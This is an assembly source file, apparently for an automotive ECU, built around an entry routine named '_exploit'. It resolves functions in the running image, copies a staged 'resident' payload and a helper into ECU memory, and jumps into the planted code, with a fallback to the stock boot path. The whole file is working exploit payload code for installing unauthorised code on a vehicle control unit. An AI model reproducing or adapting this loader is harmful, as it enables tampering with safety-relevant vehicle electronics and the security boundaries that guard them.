/* One-shot self-resolving loader for the shared TSS3 request signer. An
 * unknown image or a failed application validity check hands the ECU to the
 * stock boot handoff; nothing is installed on that path. */
#ifndef RESOLVER_OUTPUT_BASE
#error RESOLVER_OUTPUT_BASE is required
#endif
#ifndef STAGED_RESIDENT_BASE
#error STAGED_RESIDENT_BASE is required
#endif
#ifndef STAGED_HELPER_BASE
#error STAGED_HELPER_BASE is required
#endif
#ifndef INSTALL_RESIDENT_BASE
#error INSTALL_RESIDENT_BASE is required
#endif
#ifndef RESIDENT_SIZE
#error RESIDENT_SIZE is required
#endif
#ifndef RESIDENT_GUARD_SIZE
#error RESIDENT_GUARD_SIZE is required
#endif
#ifndef INSTALL_HELPER_BASE
#error INSTALL_HELPER_BASE is required
#endif
#ifndef HELPER_SIZE
#error HELPER_SIZE is required
#endif
#if (RESIDENT_SIZE & 3) != 0
#error RESIDENT_SIZE must be word-aligned
#endif
#if (RESIDENT_GUARD_SIZE & 3) != 0
#error RESIDENT_GUARD_SIZE must be word-aligned
#endif
#if (HELPER_SIZE & 3) != 0
#error HELPER_SIZE must be word-aligned
#endif
#if ((STAGED_RESIDENT_BASE | STAGED_HELPER_BASE | INSTALL_RESIDENT_BASE | INSTALL_HELPER_BASE) & 3) != 0
#error request-signer copy addresses must be word-aligned
#endif

    .section .text.entry,"ax"
    .global _exploit
_exploit:
    /* The resolver reports the stock boot handoff through one stack word:
     * no private RAM cell exists before resolution. */
    add -8, sp
    mov 0, r6
    mov RESOLVER_OUTPUT_BASE, r7
    mov sp, r8
    jarl _resolve_request_signer_image, lp
    ld.w 0[sp], r22
    add 8, sp
    cmp r0, r10
    bne request_signer_stock_handoff

    mov RESOLVER_OUTPUT_BASE, r20
    mov 5, r21
.L_boot_calls:
    ld.w 0[r20], r12
    jarl [r12], lp
    add 4, r20
    add -1, r21
    cmp r0, r21
    bne .L_boot_calls
    cmp r0, r10
    bne request_signer_stock_handoff

    .global request_signer_install
request_signer_install:
    mov STAGED_RESIDENT_BASE, r6
    mov INSTALL_RESIDENT_BASE, r7
    movea RESIDENT_SIZE, r0, r8
.L_copy_resident:
    ld.w 0[r6], r9
    st.w r9, 0[r7]
    add 4, r6
    add 4, r7
    add -4, r8
    cmp r0, r8
    bne .L_copy_resident
    movea RESIDENT_GUARD_SIZE, r0, r8
.L_clear_resident_guard:
    st.w r0, 0[r7]
    add 4, r7
    add -4, r8
    cmp r0, r8
    bne .L_clear_resident_guard
    ld.w -4[r7], r9
    syncp
    synci

    mov STAGED_HELPER_BASE, r6
    mov INSTALL_HELPER_BASE, r7
    movea HELPER_SIZE, r0, r8
.L_copy_helper:
    ld.w 0[r6], r9
    st.w r9, 0[r7]
    add 4, r6
    add 4, r7
    add -4, r8
    cmp r0, r8
    bne .L_copy_helper
    ld.w -4[r7], r9
    syncp
    synci

    .global request_signer_resident_handoff
request_signer_resident_handoff:
    mov INSTALL_RESIDENT_BASE, r12
    jmp [r12]

    /* The stock entry runs the boot calls again and takes the stock path for
     * either validity result. Without one, stay put. */
    .global request_signer_stock_handoff
request_signer_stock_handoff:
    cmp -1, r22
    be request_signer_fail_loop
    jmp [r22]

    .global request_signer_fail_loop
request_signer_fail_loop:
    br request_signer_fail_loop
